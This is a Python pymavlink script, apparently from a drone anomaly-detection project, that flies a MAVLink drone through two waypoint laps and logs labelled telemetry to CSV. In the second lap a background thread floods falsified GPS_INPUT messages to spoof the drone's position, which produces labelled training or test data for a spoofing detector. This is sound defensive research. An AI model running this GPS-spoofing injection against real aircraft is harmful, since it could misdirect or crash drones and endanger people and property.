from pymavlink import mavutil
import time, math, threading, csv, os
from datetime import datetime

CONNECTION  = 'udpin:0.0.0.0:14555'
LOG_FILE    = 'data/live_telemetry.csv'
ALTITUDE    = 50
WAYPOINTS   = [(38.8200,-76.8700),(38.8200,-76.8500),(38.8050,-76.8500),(38.8050,-76.8700)]
GPS_OFFSET_LAT = 0.002
GPS_OFFSET_LON = 0.003
FLOOD_HZ    = 0.02

HEADERS = ['timestamp','label','lat','lon','alt','relative_alt',
           'vx','vy','vz','roll','pitch','yaw','rollspeed','pitchspeed','yawspeed',
           'xacc','yacc','zacc','xgyro','ygyro','zgyro',
           'press_abs','temperature','fix_type','satellites_visible']

spoofing    = False
keep_going  = True
current_lat = 38.8117
current_lon = -76.8644

def flood_thread_fn(d):
    global spoofing, keep_going, current_lat, current_lon
    while keep_going:
        if spoofing:
            try:
                fake_lat = current_lat + GPS_OFFSET_LAT
                fake_lon = current_lon + GPS_OFFSET_LON
                d.mav.gps_input_send(
                    int(time.time()*1e6), 0,
                    (mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_VEL_HORIZ |
                     mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_VEL_VERT |
                     mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_SPEED_ACCURACY),
                    0, 0, 0,
                    int(fake_lat*1e7), int(fake_lon*1e7),
                    float(ALTITUDE), 1.0, 1.0, 0, 0, 0, 0, 10, 0)
            except: pass
        time.sleep(FLOOD_HZ)

def fly_to(d, lat, lon, alt):
    d.mav.send(mavutil.mavlink.MAVLink_set_position_target_global_int_message(
        0, d.target_system, d.target_component,
        mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT,
        0b0000111111111000,
        int(lat*1e7), int(lon*1e7), alt,
        0,0,0, 0,0,0, 0,0))

def get_dist(d, tlat, tlon):
    m = d.recv_match(type='GLOBAL_POSITION_INT', blocking=True, timeout=2)
    if not m: return 999
    R=6371000
    p1,p2=math.radians(m.lat/1e7),math.radians(tlat)
    dp=math.radians(tlat-m.lat/1e7)
    dl=math.radians(tlon-m.lon/1e7)
    a=math.sin(dp/2)**2+math.cos(p1)*math.cos(p2)*math.sin(dl/2)**2
    return R*2*math.atan2(math.sqrt(a),math.sqrt(1-a))

def get_tel(d, label):
    global current_lat, current_lon
    row = {h: None for h in HEADERS}
    row['timestamp'] = datetime.utcnow().isoformat()
    row['label'] = label
    for mt in ['GLOBAL_POSITION_INT','ATTITUDE','RAW_IMU','SCALED_PRESSURE','GPS_RAW_INT']:
        m = d.recv_match(type=mt, blocking=True, timeout=0.2)
        if not m: continue
        if mt=='GLOBAL_POSITION_INT':
            current_lat = m.lat/1e7
            current_lon = m.lon/1e7
            row.update(lat=current_lat, lon=current_lon,
                      alt=m.alt/1000, relative_alt=m.relative_alt/1000,
                      vx=m.vx/100, vy=m.vy/100, vz=m.vz/100)
        elif mt=='ATTITUDE':
            row.update(roll=round(math.degrees(m.roll),3),
                      pitch=round(math.degrees(m.pitch),3),
                      yaw=round(math.degrees(m.yaw),3),
                      rollspeed=round(m.rollspeed,4),
                      pitchspeed=round(m.pitchspeed,4),
                      yawspeed=round(m.yawspeed,4))
        elif mt=='RAW_IMU':
            row.update(xacc=m.xacc, yacc=m.yacc, zacc=m.zacc,
                      xgyro=m.xgyro, ygyro=m.ygyro, zgyro=m.zgyro)
        elif mt=='SCALED_PRESSURE':
            row.update(press_abs=m.press_abs, temperature=m.temperature/100)
        elif mt=='GPS_RAW_INT':
            row.update(fix_type=m.fix_type, satellites_visible=m.satellites_visible)
    return row

def run():
    global spoofing, keep_going

    print("""
SKYWATCH - STEALTH ATTACK TEST
LAP 1: Clean normal flight
LAP 2: GPS manipulated (looks normal on QGC)
Detector should catch LAP 2
    """)

    os.makedirs('data', exist_ok=True)
    if os.path.exists(LOG_FILE):
        os.remove(LOG_FILE)
    f = open(LOG_FILE, 'w', newline='')
    w = csv.DictWriter(f, fieldnames=HEADERS)
    w.writeheader()
    f.flush()

    print("[TEST] Connecting...")
    d = mavutil.mavlink_connection(CONNECTION)
    d.wait_heartbeat()
    print(f"[TEST] Connected — System {d.target_system}")

    threading.Thread(target=flood_thread_fn, args=(d,), daemon=True).start()

    rows = 0
    try:
        d.set_mode('GUIDED')
        time.sleep(1)
        d.mav.command_long_send(d.target_system, d.target_component,
            mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0,1,0,0,0,0,0,0)
        print("[TEST] Arming...")
        time.sleep(3)
        d.mav.command_long_send(d.target_system, d.target_component,
            mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0,0,0,0,0,0,0,ALTITUDE)
        print("[TEST] Airborne...")
        time.sleep(10)

        # LAP 1 - clean
        print("\n[TEST] LAP 1 - Clean normal flight")
        for i,(wlat,wlon) in enumerate(WAYPOINTS):
            fly_to(d, wlat, wlon, ALTITUDE)
            while True:
                dist = get_dist(d, wlat, wlon)
                row = get_tel(d, 'normal')
                w.writerow(row); f.flush(); rows+=1
                print(f"[TEST] LAP1 WP{i+1} dist:{dist:.0f}m rows:{rows}", end='\r')
                if dist < 8:
                    print(f"\n[TEST] WP{i+1} reached")
                    break
                time.sleep(0.4)

        # LAP 2 - stealth spoof
        print("\n[TEST] LAP 2 - STEALTH SPOOF ACTIVE")
        spoofing = True

        for i,(wlat,wlon) in enumerate(WAYPOINTS):
            fly_to(d, wlat, wlon, ALTITUDE)
            while True:
                dist = get_dist(d, wlat, wlon)
                row = get_tel(d, 'gps_spoof')
                w.writerow(row); f.flush(); rows+=1
                print(f"[TEST] LAP2 SPOOFING WP{i+1} dist:{dist:.0f}m rows:{rows}", end='\r')
                if dist < 8:
                    print(f"\n[TEST] WP{i+1} reached")
                    break
                time.sleep(0.4)

        spoofing = False
        print(f"\n[TEST] Done — {rows} rows logged")

    except KeyboardInterrupt:
        print(f"\n[TEST] Stopped — {rows} rows logged")
    finally:
        keep_going = False
        f.close()

if __name__ == '__main__':
    run()
